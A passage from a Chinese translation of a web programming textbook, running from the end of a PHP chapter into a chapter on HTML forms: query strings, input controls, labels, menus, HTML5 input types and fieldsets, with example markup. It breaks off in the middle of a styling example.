- PHP 有一种强大的数组类型，用于存储可调整大小的索引元素集合。该语言具有许多用于搜索、排序、拆分和连接以及以其他方式操作数组的函数。
- PHP 具有用于读取和写入文件及目录的简单函数，例如 file_get_contents、file 和 scandir。
- PHP 可以创建带有构造函数、字段和方法的对象类，就像许多面向对象的语言一样。
- PHP 对象使用 $this 引用来引用自己的字段和方法。

## 参考资料

- PHP 主页：http://www.php.net/
- 类型：http://www.php.net/manual/en/language.types.php
- 运算符：http://www.php.net/manual/en/language.operators.php
- 表达式：http://www.php.net/manual/en/language.expressions.php
- 数学函数：http://www.php.net/manual/en/ref.math.php
- 字符串函数：http://www.php.net/strings
- 控制语句：http://www.php.net/if
- 数组函数：http://www.php.net/manual/en/ref.array.php
- 文件系统函数：http://www.php.net/manual/en/ref.filesystem.php
- W3Schools PHP 教程：http://www.w3schools.com/PHP/
- 实用 PHP 编程：http://budzailla.com/phpwiki/（免费在线 PHP 书籍）
- PHP Cookbook：http://commons.oreilly.com/wiki/index.php/PHP_Cookbook
- PHP 安全指南：http://phpsec.org/php-security-guide.pdf
- PHP 服务器设置：http://php.net/manual/en/ini.core.php
- 编程语言与胡须：
  - a) http://blogs.msdn.com/b/.../archive/2008/04/28/computer-languages-and-facial-hair-take-two.aspx
- words.txt 输入文件：http://www.webstepbook.com/words.txt
- Xdebug 主页：http://xdebug.org/
- PHP.net 类和对象：http://php.net/manual/en/language.oop5.php





# 第 6 章 表单

![](img/b9238616310716971170a44e5b96fc70_222_0.png)

## 简介

迄今为止我们看到的页面都是单向的信息流。浏览器向 Web 服务器请求页面，服务器将该页面发送回来。即使在服务器端编程语言生成的动态页面中，用户及其浏览器与 Web 服务器之间也没有太多通信，除了“请给我这个页面”。

在本章中，我们将学习浏览器向 Web 服务器提交数据的一种方式。这些数据可能用于服务器搜索其数据库，以获取发送回浏览器的信息。也可能用于处理来自在线业务的订单。或者可能是您通过 Web 邮件系统发送的消息。

发送此类信息的关键是一个名为表单的 HTML 元素。在本章中，我们将学习如何创建表单，以便从 Web 服务器存储和检索信息。在后面的章节中，我们将看到如何编写服务器端代码来处理表单发送的信息。

## 6.1 表单基础

表单

网页上的一组 UI 控件，允许用户向 Web 服务器提交信息。

HTML 表单是一组允许用户向 Web 服务器提交信息的控件。控件是按钮、复选框和文本字段等元素。用户在表单中输入或点击相关信息，然后按下按钮将表单数据提交到服务器。表单是向服务器端 Web 应用程序或服务提交信息的几种方式之一。

这使用了 Ajax，将在后面的章节中讨论。

### 6.1.1 参数化页面和查询字符串

当您访问 Google 时，初始页面只是一个基本页面。用户喜欢 Google 的简洁性；它几乎只包含一个用于输入查询的文本框和一个搜索按钮。事实证明，Google 首页上的文本框和搜索按钮是表单的一个示例。当您点击搜索时，表单中的数据（您查询的文本）会被提交到 Google 的服务器。当您按下搜索按钮时，浏览器会将您导航到类似于以下的 URL（针对查询 "Obama"）：

### 章节大纲

- 6.1 表单基础
- 6.1.1 参数和查询字符串
- 6.1.2 简单表单
- 6.2 表单控件
- 6.2.1 文本框
- 6.2.2 复选框和单选按钮
- 6.2.3 标签
- 6.2.4 下拉菜单和列表
- 6.2.5 重置按钮
- 6.2.6 HTML5 中的新表单控件
- 6.2.7 分组控件（字段集）
- 6.2.8 表单样式
- 6.3 提交数据
- 6.3.1 URL 编码
- 6.3.2 隐藏输入参数
- 6.3.3 HTTP 请求：GET 与 POST
- 6.3.4 上传文件
- 6.4 在 PHP 中处理表单数据
- 6.4.1 超全局关联数组
- 6.4.2 使用 $_GET 和 $_POST
- 6.4.3 处理上传的文件
- 6.5 案例研究：词汇测验
- 6.5.1 选择随机单词
- 6.5.2 提交猜测
- 6.5.3 最终文件内容

http://www.google.com/search?q=Obama

正如我们将在本教程后面详细讨论的那样，有些网页实际上是运行在服务器上的程序，并将 Web 内容作为其输出发送回。前面的 Google 搜索 URL 就是这样一个程序。该程序的 URL 是 http://www.google.com/search。搜索程序检查您的查询，并输出表示该查询的 Google 结果的 HTML。您在浏览器中看到的结果页面实际上是运行在 Google 服务器上的此程序的输出。

服务器端程序可以接受参数以影响其运行方式。考虑到 Google 结果页面，这很合理：它需要知道您的搜索查询，以便生成适当的相关 HTML 输出。查看 URL，您可以看到 URL 末尾的参数。这些称为查询参数。

查询字符串

从浏览器传递到 Web 服务器的一组参数，通常通过将它们放在 URL 末尾来实现。

一个 URL 可能包含多个查询参数。给定 URL 中所有参数的集合称为其查询字符串。查询字符串的语法以写在 URL 末尾的 ? 字符开始。之后，查询字符串包含一组由 & 字符分隔的 name=value 对。一般语法与示例 6.1 中显示的格式匹配。

```
URL?name1=value1&name2=value2&name3=value3...
```

### 示例 6.1 URL 查询字符串语法模板

例如，在以下 URL 中，名为 q 的参数被赋予值 miserable+failure，名为 start 的参数具有值 10。此 URL 在 Google 中搜索短语 "miserable failure"，并显示从第 10 个匹配项开始的搜索结果。

```
http://www.google.com/search?q=miserable+failure&start=10
```

查询字符串

### 6.1.2 简单表单

| 元素 | form |
| :--- | :--- |
| 描述 | 供用户填写并提交到 Web 服务器的数据表单（块级） |
| 语法 | `<form action="server URL" ><br>form controls<br></form>` |

让我们创建一个简单的表单来提交 Google 查询。此表单将替换 http://www.google.com/ 首页。

表单本质上是一个用户界面，用于构建查询字符串以向服务器端程序传递参数。表单由 HTML form 元素表示，可以放置在网页的 body 中。form 标签需要一个名为 action 的属性，用于指定应提交表单数据的服务器目标 URL。

如前所述，我们要提交信息的服务器端程序位于 http://www.google.com/search。该程序需要一个名为 q（"query" 的缩写）的参数，表示要搜索的文本。（Google 将其参数称为 q 而不是 query，因为它短 4 个字符，当您的网站每天有数百万次访问时，每个字节都很重要。）

示例 6.2 中的代码实现了一个可以向 Google 服务器提交查询的表单。（注释是可选的，仅用于澄清。）

```
<form action="http://www.google.com/search">
<div>
Type your Google query:
<input name="q" /> <!-- text box -->
<input type="submit" /> <!-- submit button -->
</div>
</form>
```

![](img/b9238616310716971170a44e5b96fc70_225_0.png)

### 示例 6.2 基本表单

每个表单都有一组控件；此表单只包含一个文本框。文本框是使用 input 元素创建的。input 标签不包含内容且是自闭合的，如 br、hr、img 和 link。

| 元素 | input |
| :--- | :--- |
| 描述 | 用户输入控件（内联） |
| 语法 | `<input type="type of control" attributes />` |

表单还必须有一个提交按钮，以允许用户将表单数据提交到 Web 服务器。提交按钮也是使用 input 元素创建的。这两个控件由 type 属性区分，该属性指定要显示的控件类型。如果未给出 type，则显示单行文本框。如果指定了 "submit" 类型，浏览器将显示提交查询按钮。（正如我们将在本章后面看到的，input 元素还用于生成其他 UI 控件，包括单选按钮和复选框。）

当点击提交查询按钮时，浏览器会为我们构建一个查询字符串 URL，并从 Web 服务器请求该 URI 的内容。每个 input 控件上的 name 属性告诉浏览器为每个数据片段赋予什么查询参数名称。我们的文本框名为 "q"，因此如果我们在文本框中输入 "pretzels" 并点击提交查询，浏览器将把我们导航到以下 URL：

```
http://www.google.com/search?q=pretzels
```

为要提交其值的每个控件设置 name 属性非常重要。没有它，浏览器将不知道如何将该控件的数据发送到服务器，因此不会为其发送任何值。每个名称都应该是唯一的，类似于之前看到的 id 属性。

input 标签上的另一个有用属性是 value。value 属性的含义取决于您使用的 input 控件类型。当控件是文本框时，value 指定页面首次加载时要放置在文本框中的初始文本。当您希望文本框中有一个默认初始值时，这很有用。当控件是提交按钮时，value 指定要放置在按钮上的文本。我们在示例 6.3 中的表单修改版演示了 value 属性。表 6.1 总结了 input 元素的关键属性。





## 示例 6.3 带有值属性的基本表单

```html
<form action="http://www.google.com/search">
<div>
Type your Google query:
<input name="q" value="Captain Planet" />
<input type="submit" value="Search Google" />
</div>
</form>
```

![](img/b9238616310716971170a44e5b96fc70_226_0.png)

| 属性 | 值 | 描述 |
|---|---|---|
| type | button, checkbox, file, hidden, password, radio, reset, submit, text, ... | 控件类型 |
| name | text | 控件的参数名称（应唯一） |
| value | text | 控件的“值”（取决于控件）；例如，在文本框上使用时，指定初始文本 |

## 表 6.1 常见输入属性

```html
<input name="q" value="Captain Planet" />
```

![](img/b9238616310716971170a44e5b96fc70_226_1.png)

在我们的表单中，消息文本、输入文本框和“提交查询”按钮都显示在同一行，尽管它们在 HTML 源代码中被换行符分隔。UI 控件是内联元素，因此必须嵌套在适当的块级元素中，页面才能是有效的 HTML。表单不是直接存储内联内容的有效块级元素，因此需要将控件放入其他元素中。我们选择将控件放入表单内的 `div` 元素中。

## 自我检查

- 1. 获取搜索词 "McCain" 的 Google 搜索结果会使用什么 URL 和查询字符串？获取从结果 #5 开始的 "Palin" 结果会使用什么 URL？
- 2. 表单控件上的 name 和 id 属性有什么区别？id 可以替代 name 吗？
- 3. value 属性在文本框控件上起什么作用？在提交按钮上呢？

## 6.2 表单控件

表单中有许多 HTML 元素表示用户界面控件或小部件。这些控件允许用户输入将发送到 Web 服务器的信息。本节介绍的控件包括按钮、单选按钮、复选框、下拉菜单、列表框、文本框和文本区域。这些控件在图 6.1 中所示。

| 控件 | 示例 |
|---|---|
| 文本框 | 在此处输入您的姓名 |
| 文本区域 | 在此处输入您的评论。 |
| 按钮 | 推我的按钮！ |
| 复选框 | 早上 下午 晚上 |
| 单选按钮 | 自取 送货 |
| 下拉菜单 | 教父 |
| 列表框 | 布鲁克林 曼哈顿 皇后区 |

图 6.1 HTML 用户界面控件

在本节的所有示例中，我们的表单都将使用 action URL http://www.webstepbook.com/params.php。这是作者设置的一个页面，仅用于回显发送到它的所有查询参数。

### 6.2.1 文本框

| 元素 | input |
|---|---|
| 描述 | 用于输入单行文本的框（内联） |
| 语法 | <input type="text" name="name" attributes /> |

最简单的表单输入类型是文本框，它允许用户输入街道地址、姓名或邮政编码等文本。HTML 有两种文本输入框：单行文本框和多行文本区域。

如前所述，文本框是使用 input 元素创建的。虽然不是必需的，但标签的 type 属性应设置为 text 以指示文本框。我们还将为标签提供一个具有唯一值的 name 属性。

文本框可以在其 input 标签中指定其他属性。value 属性指定要在框中显示的任何初始文本。size 属性指定文本框在屏幕上应显示的字符长度。用户仍然可以输入超过 size 个字符，但如果用户输入太多，部分文本将滚出视图。maxlength 属性限制用户可以输入到文本框中的最大字符数。

表 6.2 列出了文本框的有用属性。HTML5 引入了几种有用属性，例如在用户开始输入之前向框中添加“占位符”文本、最初将键盘焦点赋予特定表单字段，或指示给定字段是必填项或匹配某个文本模式。在旧浏览器中，这些新属性会被忽略。（我们将在 Web 安全章节中讨论其中一些属性，即用于验证输入的属性。）

| 属性 | 值 | 描述 |
| :--- | :--- | :--- |
| value | text | 文本框中显示的初始文本 |
| size | integer | 文本框的可见长度（字符数） |
| maxlength | integer | 可以输入到文本框中的最大字符数 |
| autocomplete | on, off | 是否提供文本建议以自动完成该字段 |
| autofocus | autofocus | 使控件最初接收键盘焦点 |
| novalidate | novalidate | 指示浏览器在提交前不检查值 |
| placeholder | text | 用户应输入内容的提示或示例；显示为浅灰色文本，当用户单击字段时消失 |
| pattern | regular expr. | 指示有效输入的正则表达式（后文将介绍） |
| required | required | 如果留空，浏览器是否应显示错误 |

表 6.2 文本框属性

示例 6.4 演示了两个文本框，其中一个设置了多个其他属性。

```html
<form action="http://www.webstepbook.com/params.php">
<div>
ID number:
<input type="text" name="idnumber" /> <br />
First name:
<input type="text" name="fname" size="30"
maxlength="20" value="Jethro" />
<input type="submit" />
</div>
</form>
```

![](img/b9238616310716971170a44e5b96fc70_228_0.png)

示例 6.4 文本框

请记住，文本框与所有其他 UI 控件一样，都是内联元素。如果我们希望它们分行显示，必须使用 br 标签将它们分开，或将它们封装在单独的块级元素（如 div）中。

| 元素 | textarea |
| :--- | :--- |
| 描述 | 用于输入多行文本的框（内联） |
| 语法 | `<textarea name="name" rows="height" cols="width">`<br>初始文本<br>`</textarea>` |

如果希望允许用户输入多行文本，请使用 textarea 元素。与 input 标签不同，textarea 不是自闭合标签。尽管它有多行且可能很大，但 textarea 被视为内联元素，必须封装在适当的块级元素中；例如，textarea 不能直接放在页面的 body 内。

放在开头 `<textarea>` 和闭合 `</textarea>` 标签之间的任何文本，在页面加载时都将显示为区域中的初始文本。如果未写入文本，文本区域最初将为空白。

rows 和 cols 属性指定文本区域应有多少行和多少列。这些并非对可以占据文本区域的文本量的硬性限制；如果输入更多文本，将出现滚动条。

示例 6.5 演示了一个文本区域。请注意，闭合 `</textarea>` 标签没有缩进。这是因为如果缩进它，该空白将成为文本区域内初始文本的一部分。如果不希望这样，则不得缩进闭合标签。

```html
<form action="http://www.webstepbook.com/params.php">
<div>
Comments: <br />
<textarea name="comments" rows="4" cols="20">
Type your comments here.
</textarea> <br />
<input type="submit" />
</div>
</form>
```

![](img/b9238616310716971170a44e5b96fc70_229_0.png)

## 示例 6.5 多行文本区域

默认情况下，如果 textarea 中的单词太长，会换行到下一行。实际上没有符合标准的方法来关闭此功能；目前必须在 textarea 标签中使用非标准的 wrap="off" 属性。

HTML5 引入了许多新的专用文本框类型，用于输入特定类型的文本。可以通过为 input 标签的 type 属性设置表 6.3 中所示的值之一来请求这些类型。它们中的大多数看起来和行为都与普通文本框相同，只不过浏览器会尝试限制用户输入的文本，以确保其对给定类型的输入有效。例如，email 类型将用户限制为输入电子邮件地址，而 number 类型将输入限制为数字（在某些浏览器中，它提供上/下箭头来循环浏览数字）。

```html
<input type="email" />
<input type="number" min="1" max="100" />
<input type="number" min="0.0" max="4.0" step="0.1" /> <!-- real numbers -->
```





| 类型 | 描述 | 外观 |
| :--- | :--- | :--- |
| email | 电子邮件地址 | [icon] email@example.com |
| number | 整数（或实数，如果启用）（可提供 min、max、step 属性） | 12345 [spinner] |
| search | 用作搜索查询一部分的文本 | html5 input types |
| tel | 电话号码 | +1-206-687-5309 |
| url | 互联网地址（URL） | http://webstepbook.com/ |

### 表 6.3 HTML5 新文本框类型

编写本教材时，并非所有浏览器（甚至最新版本）都很好地支持这些新的 HTML5 输入类型。但是，如果在不支持这些类型的浏览器中使用它们，浏览器只会显示一个普通文本框，因此使用它们相对安全。

## 6.2.2 复选框和单选按钮

| 元素 | input |
| :--- | :--- |
| 描述 | 复选框（内联） |
| 语法 | `<input type="checkbox" name="name" /> text` |

复选框和单选按钮允许用户从一组固定选项中进行选择。当选项相互独立且用户可能希望不选、选一个或选多个时，使用复选框。例如，照片托管网站使用复选框，以便用户可以选择查看彩色照片、黑白照片或两者皆选。复选框表示为 type 为 checkbox 的 input 标签。示例 6.6 演示了复选框的使用。

```
<form action="http://www.webstepbook.com/params.php">
<div>
Font options:
<input type="checkbox" name="bold" /> Bold
<input type="checkbox" name="italic" checked="checked" /> Italic
<input type="submit" />
</div>
</form>
```

![](img/b9238616310716971170a44e5b96fc70_230_0.png)

### 示例 6.6 复选框

在 HTML 中，如此多不同的控件使用相同的 input 元素，这可能看起来很奇怪。为什么没有复选框元素？似乎表单（于 1996 年在 HTML 3 中引入）的设计者没有预料到它们在充满交互式网站的现代网络中会被如此广泛地使用。现在，每当我们想在页面上放置控件时，都只能接受这些奇怪的设计决策。

提交带有复选框的表单时，浏览器会找出所有已选中的复选框，并以值 on 提交它们。未选中的复选框不会包含在 URL 中。例如，如果用户选中了 Bold 复选框且未选中 Italic 复选框，然后提交表单，将获取以下 URL 和查询字符串：
http://www.webstepbook.com/params.php?bold=on
如果提交表单时两个复选框都已选中，查询字符串将如下所示：

http://www.webstepbook.com/params.php?bold=on&italic=on

可选的 checked 属性指定页面出现时复选框应最初处于选中状态。如果未设置 checked 属性，则复选框最初将处于未选中状态。奇怪的是，checked 属性的唯一有效值是 "checked"。事实上，没有相应的 "unchecked" 值或任何方式来指定未选中的复选框。具体来说，如果为 checked 设置任何值，它都会选中复选框，但只有 checked="checked" 是有效的 HTML。指示未选中复选框的唯一方法是缺少 checked 属性。

该属性之所以这样工作，是因为在过去的 HTML 版本中，你只需写 checked，而不需要等号或带引号的值。但在较新的 HTML 版本中，每个属性都需要有一个名称、一个等号和一个带引号的值。首选样式是，如果要启用这些属性，则将它们的值设置为与其自身名称相同。本章后面将看到其他此类属性，例如 disabled 和 readonly。

| 元素 | input |
| :--- | :--- |
| 描述 | 单选按钮（内联） |
| 语法 | `<input type="radio" name="group" value="param" /> text` |

单选按钮允许用户从一组选项中选择一个。例如，旅游网站可能使用单选按钮来允许用户选择要搜索的航班类型，例如往返、单程或多城市。单选按钮表示为 type 为 radio 的 input 标签。

name 属性指定一组按钮。通常每个控件都应该有一个唯一的名称，但如果给多个单选按钮相同的名称，浏览器将确保在任一时刻只能选中一个单选按钮。示例 6.7 演示了单选按钮的使用。

```
<form action="http://www.webstepbook.com/params.php">
<div>
Text color:
<input type="radio" name="color" value="red" /> Red
<input type="radio" name="color" value="green" /> Green
<input type="radio" name="color" value="purple"
checked="checked" /> Purple
<input type="radio" name="color" value="blue" /> Blue
<input type="submit" />
</div>
</form>
```

![](img/b9238616310716971170a44e5b96fc70_231_0.png)

### 示例 6.7 单选按钮

与复选框一样，可选的 checked 属性指定页面出现时单选按钮应最初处于选中状态。由于单选按钮组通常要求始终选择恰好一个选项，因此通常最好将某个选项设置为最初选中。

常见错误：忘记为单选按钮设置 value
单选按钮的 value 属性是可选的，但没有它，按钮就不太有用。如果你不为组中的每个单选按钮提供值，那么无论提交表单时选中哪个，浏览器都会以值 on 提交该参数。

考虑示例 6.8 的代码。如果通过向服务器提交表单来测试它，你会发现，无论选择哪张信用卡，提交给服务器的 ccard 查询参数的值都只是 on。服务器将无法判断用户选择了哪张信用卡。

```
<form action="http://www.webstepbook.com/params.php">
<div>
<input type="radio" name="ccard" /> Visa
<input type="radio" name="ccard" /> MasterCard
<input type="radio" name="ccard" /> Discover <br />
<input type="submit" />
</div>
</form>
```

### 示例 6.8 常见错误：没有 value 属性的单选按钮

使用 value 属性可以解决此问题。控件的 value 属性表示提交表单时将发送到服务器的相应查询参数的值。示例 6.9 中显示的表单新版本成功提交了信用卡数据。

```
<form action="http://www.webstepbook.com/params.php">
<div>
<input type="radio" name="ccard" value="visa" /> Visa
<input type="radio" name="ccard" value="mastercard" /> MasterCard
<input type="radio" name="ccard" value="discover" /> Discover
<br /> <input type="submit" />
</div>
</form>
```

### 示例 6.9 带有 value 属性的错误更正

请注意，value 不需要与单选按钮旁边的文本完全匹配。它可以是你喜欢的任何内容；无论你需要传递给服务器的值是什么。

## 6.2.3 标签

| 元素 | label |
| 描述 | 控件的可点击文本标签（内联） |
| 语法 1 | <label>control and label text</label> |
| 语法 2 | <label for="id of control">label text</label> |

单选按钮和复选框通常附带一段描述选择的文本，如上述示例所示。但是，如果你尝试点击该文本，你会发现它不会导致相邻的框或按钮被选中。这是因为浏览器无法知道该文本与按钮相关联。如果你希望浏览器将一段文本与附近的单选按钮或复选框关联起来（并使其可点击），则必须使用另一个名为 label 的元素将该文本包装起来。

使用 label 元素有两种方法。第一种是将控件元素和相邻文本嵌套在 <label> 元素中，如示例 6.10 所示。请注意，现在你可以点击文本来选中相邻的复选框。还请注意，label 在页面上没有特定的外观；它只是显示其中的文本。label 的关键方面在于用户可以点击它来激活附近的控件。

```
<form action="http://www.webstepbook.com/params.php">
<div>
    Font options:
    <label><input type="checkbox" name="bold" /> Bold</label>
    <label><input type="checkbox" name="italic" /> Italic</label>
    <input type="submit" />
</div>
</form>
```

![](img/b9238616310716971170a44e5b96fc70_233_0.png)

### 示例 6.10 标签

使用 label 的另一种方法是为每个控件赋予一个 id 属性，就像我们之前在 CSS 中使用的那样。然后，页面上的任何位置的 label 都可以通过在其中放置一个 for 属性并将该属性的值设置为与控件的 id 相同的值来定位该控件。id 不需要与控件的 name 相同，尽管在我们的示例中是相同的。

```
<form action="http://www.webstepbook.com/params.php">
<div>
    Font options:
    <input id="bold" type="checkbox" name="bold" />
    <label for="bold">Bold</label>
    <input id="italic" type="checkbox" name="italic" />
    <label for="italic">Italic</label> <br />
    <label for="bold">Click me to check the bold box too!</label> <br />
    <input type="submit" />
</div>
</form>
```

![](img/b9238616310716971170a44e5b96fc70_233_1.png)

![](img/b9238616310716971170a44e5b96fc70_233_2.png)

### 示例 6.11 标签（第二种样式）

（Jessica 喜欢第二种方法，因为控件作为 label 的子元素在语义上说不通，而且 label 之后可以放在页面上的任何位置。Marty 喜欢第一种方法，因为它更简洁，而且不需要在控件上使用 id 属性。两种用法都是正确的，都是有效的 HTML，因此请选择你偏好的一种。）

尽管 label 元素不是必需的，没有它控件仍能正常显示，但我们建议始终在控件上使用 label 元素，原因如下：

- *功能性*：当用户单击 label 元素文本时，光标将移动到该选项，相关控件将被选中，而无需单击控件本身。





要允许用户一次选择多个选项，必须对 HTML 代码做两处更改：

- 在 select 标签上设置 multiple 属性
- 在 select 元素的 name 属性值末尾放置一对方括号，[]

与单选按钮和复选框的 checked 属性类似，multiple 属性设置为 "multiple"。通常只有在同时将 size 设置为大于 1 的值时，设置 multiple 才有意义。select 标签的这些属性列于表 6.4 中。

页面首次加载时，默认选中第一个菜单项。如果要在下拉菜单或列表中设置不同的默认选中项，请在相应的 option 标签内使用可选的 selected 属性，其值为 "selected"。示例 6.13 演示了一个设置了多个其他属性的下拉菜单。

| 属性 | 值 | 说明 |
|---|---|---|
| selected | "selected" | 该项是否应最初被选中（默认否） |

### 表 6.5 option 元素的属性

```html
<form action="http://www.webstepbook.com/params.php">
<div>
<select name="vehicletype[]" size="4" multiple="multiple">
<option>Truck</option>
<option>SUV</option>
<option>Van</option>
<option>Car</option>
<option selected="selected">Hybrid</option>
<option>Motorcycle</option>
</select>
<input type="submit" />
</div>
</form>
```

![](img/b9238616310716971170a44e5b96fc70_235_0.png)

### 示例 6.13 带有其他属性的下拉菜单

创建菜单时值得了解的另一个有用元素是 optgroup，它表示一组选项。选项组显示为不可选择的菜单项，用于将菜单选择项分组在一起。optgroup 标签嵌套在 select 内，并包围其要标记的选项项组。必需的 label 属性定义组的文本标签。示例 6.14 演示了 optgroup。

```html
<form action="http://www.webstepbook.com/params.php">
<div>
<select name="vehicleType" size="7">
<optgroup label="Lots of Gas">
<option>Truck</option>
<option>SUV</option>
</optgroup>
<optgroup label="Not So Much Gas">
<option>Car</option>
<option>Hybrid</option>
<option>Motorcycle</option>
</optgroup>
</select>
<input type="submit" />
</div>
</form>
```

![](img/b9238616310716971170a44e5b96fc70_236_0.png)

### 示例 6.14 选项组

如果复选框/单选按钮和菜单都可以用来让用户做出选择，并且都可以设置为允许单选或多选，那么何时应该使用单选按钮和复选框，何时应该使用菜单？菜单占用的空间更少，尤其是在选项较多时。菜单的缺点是用户无法一次看到所有选项。可以使用 size 属性调整菜单中查看的选项数量，但对于长选项列表，可能仍会有一些选项被隐藏。不过，如果选项很明显且排列良好，这可能并不重要。例如，如果要让用户选择其所在的州，只要选项按字母顺序列出，轻松在列表中找到某个州，那么用户看到所有选项可能并不重要。

> 样式建议
> 单选按钮 vs.
> 复选框 vs. 菜单

单选按钮/复选框具有互补的优点和缺点；用户可以看到所有选项，但显示选项会占用更多屏幕空间。最终，你应该权衡这些因素，并运用良好判断力在单选按钮/复选框与菜单之间做出选择，但一个很好的经验法则是：当有大量选项需要列出或屏幕空间有限时，使用菜单。否则，使用单选按钮或复选框。

## 6.2.5 重置按钮

| 元素 | input |
| 说明 | 重置按钮（内联） |
| 语法 | `<input type="reset" value="button text" />` |

HTML 提供了另一种按钮，可将表单数据重置为初始状态。重置按钮是 type 为 reset 的 input 元素。按钮上的文本由其 value 属性指定。（如果未指定值，文本为 "Reset"。）重置按钮是可选的；它们曾经很常见，但现在许多表单不再包含它们。示例 6.15 展示了一个带有重置按钮的表单。如果更改了控件中的一些值，然后单击 Clear 按钮，它们将恢复到原始状态。

```html
<form action="http://www.webstepbook.com/params.php">
<div>
<label>Name: <input type="text" name="name" /></label> <br />
<label>Meal: <input type="text" name="meal" /></label> <br />
<label>Meat? <input type="checkbox" name="meat" checked="checked" />
</label> <br />
</div>
<input type="submit" value="Submit Meal Preferences" />
<input type="reset" value="Clear" />
</form>
```

![](img/b9238616310716971170a44e5b96fc70_237_0.png)

### 示例 6.15 重置按钮

## 6.2.6 HTML5 中的新表单控件

HTML5 提供了几种新的表单控件类型，可以通过在 input 标签上指定给定的 type 属性来创建。其中许多与输入日期和时间信息有关。这些选项很有用，因为它们会在屏幕上弹出一个漂亮的日历小部件，让用户轻松选择日期或时间。在撰写本文时，大多数当前 Web 浏览器根本不支持日期/时间输入控件。但支持会随时间改善。

| 输入类型 | 说明 |
| --- | --- |
| color | 可用选项调色板中的一种颜色 |
| range | 用于在给定范围内选择值的滑块 |
| date | 日期，例如 2013 年 1 月 17 日 |
| time | 一天中的时间，例如上午 11:15 |
| datetime | 日期和时间，例如 2013 年 1 月 17 日上午 11:15 |
| month | 特定年份的一个月，例如 2013 年 1 月 |
| week | 特定年份的一周，例如 2013 年 1 月 6-12 日 |

### 表 6.6 其他 HTML5 输入类型

示例 6.16 演示了几种日期和时间的输入类型。当用户单击其中一个字段时，它会展开为弹出日历或日期/时间选择器。

```html
<div><strong>time: </strong><input type="time" /></div>
<div><strong>datetime:</strong><input type="datetime" /></div>
<div><strong>date:</strong><input type="date" /></div>
<div><strong>month:</strong><input type="month" /></div>
<div><strong>week:</strong><input type="week" /></div>
```

![](img/b9238616310716971170a44e5b96fc70_238_0.png)

### 示例 6.16 日期和时间的 HTML5 输入类型

HTML5 还引入了五个新元素（不要与 input 标签的新 type 值混淆）用于新的表单相关控件。某些元素（例如 output 和 progress）与 JavaScript 编程结合使用时更有用，我们将在本教程后面讨论。其他元素（例如 keygen，它生成用于提交到服务器的公钥/私钥加密代码）适用于超出本教程范围的更高级应用。在编写本教程时，当前浏览器对这些元素的支持参差不齐，但正在不断改进。

| 元素 | 说明 |
| :--- | :--- |
| datalist | 带有预定义选项集的文本框 |
| keygen | 加密密钥代码生成器 |
| meter | 水平信息栏 |
| output | 用于显示输出的区域 |
| progress | 进度条 |

### 表 6.7 HTML5 新表单元素标签

datalist 是一个有趣的新元素，允许你创建一种介于文本输入框和选择框之间的输入控件。该控件将显示为文本框，但当用户开始在框中输入时，一系列选项将出现在框下方，可用作文本框中要输入文本的自动完成。如果用户不想要任何现有选项，可以输入不同的值。

要使用此元素，请创建一个 datalist 并用表示要呈现的自动完成选项的 option 标签填充它。但是，datalist 本身在网页上没有外观：要查看选项列表，必须将列表附加到页面其他位置的输入文本框。因此，请声明一个 input 元素，并将其 list 属性设置为 datalist 的 id。这将把自动完成选项列表连接到该文本框。（如果需要，同一列表可以附加到多个文本框。）示例 6.17 演示了一个基本的 datalist。





```html
<strong>Favorite character:</strong>
<input type="text" name="trek" list="trekchars" />
<datalist id="trekchars">
<option value="Picard">Picard</option>
<option value="Riker">Riker</option>
<option value="Data">Data</option>
<option value="Worf">Worf</option>
<option value="Troi">Troi</option>
</datalist>
```

![](img/b9238616310716971170a44e5b96fc70_239_0.png)

## 示例 6.17 使用 datalist 元素实现自动补全

meter 元素表示某个数值的度量描述。浏览器通常将其显示为一个水平条，部分填充或未填充（不过你可以通过各种属性和 CSS 样式更改其外观）。meter 元素通常具有 min、max 和 value 属性，用于指示所表示的范围和值。示例 6.18 展示了使用该元素来显示爱荷华州党团投票结果的方法。这些 meter 的范围设置为 0-25，尽管从技术上讲 100% 是可能的最高得票率。这是因为如果将 max 设置为 100，所有条形都只有 1/4 或更少被填充，因为没有候选人获得超过 25% 的选票，在这种情况下将 25% 设为最大值会让外观看起来更好。当然，每种情况都有不同的需求。

```html
<p><meter min="0" max="25" value="24.6"></meter> 24.6 Mitt Romney</p>
<p><meter min="0" max="25" value="24.5"></meter> 24.5 Rick Santorum</p>
<p><meter min="0" max="25" value="21.4"></meter> 21.4 Ron Paul</p>
<p><meter min="0" max="25" value="13.3"></meter> 13.3 Newt Gingrich</p>
<p><meter min="0" max="25" value="10.3"></meter> 10.3 Rick Perry</p>
```

![](img/b9238616310716971170a44e5b96fc70_239_1.png)

## 示例 6.18 meter 元素

## 6.2.7 分组控件（字段集）

| 元素 | fieldset, legend |
| :--- | :--- |
| 描述 | 一组相关的输入控件，带有可选标题（块级） |
| 语法 | `<form action="server URL"><br><fieldset><br><legend>caption text</legend><br>elements<br></fieldset><br></form>` |

当页面上有许多控件时，你可能希望找到将相关控件分组的方法，以便使用户输入更加方便。一种方法是使用 `fieldset` 和 `legend` 元素将相关控件与可选标题分组。fieldset 是一个块级元素，其默认外观是在其内容周围放置一个细实线边框。示例 6.19 展示了一个使用 fieldset 和 legend 的表单。

```html
<form action="http://www.webstepbook.com/params.php">
<fieldset>
<legend>Login Information</legend>
<input type="text" name="username" /> User Name <br />
<input type="text" name="password" /> Password
</fieldset>
</form>
```

![](img/b9238616310716971170a44e5b96fc70_240_0.png)

### 示例 6.19 使用 fieldset 分组控件

`fieldset` 元素在其分组的控件周围绘制一个框，而 `legend` 元素为框添加标题。`legend` 元素及其所有相关控件都应嵌套在 `fieldset` 元素内。`legend` 应该出现在 `fieldset` 内部的第一位，在任何其他元素之前。

顺便说一句，像这样的用户名/密码表单存在一个问题，即用户的密码以纯文本形式显示在页面上。如果你想要一个更隐蔽的密码输入框，HTML 提供了一种简单的方法，即使用 `type` 为 `"password"` 而不是 `"text"` 的 `input` 元素。

## 6.2.8 样式化表单

你可以使用许多与样式化我们学过的其他元素相同的 CSS 属性来样式化 HTML 表单和控件。为了帮助你做到这一点，你可能希望将 `id` 或 `class` 属性应用于感兴趣的控件。

样式化表单控件特别有用的 CSS 语法是 CSS `attribute selector`。这样的选择器仅适用于将特定属性设置为特定值的元素。这在表单中非常有用，因为许多控件共享相同的标签 `input`，因此属性选择器可以帮助你仅样式化提交按钮，或仅样式化单选按钮等。它使用以下语法：

```css
tag[attribute="value"] {
    property: value;
    ...
    property: value;
}
```

示例 6.20 演示了带有样式的几个控件及其在浏览器中的外观。

```html
<form action="http://www.webstepbook.com/params.php">
<div>
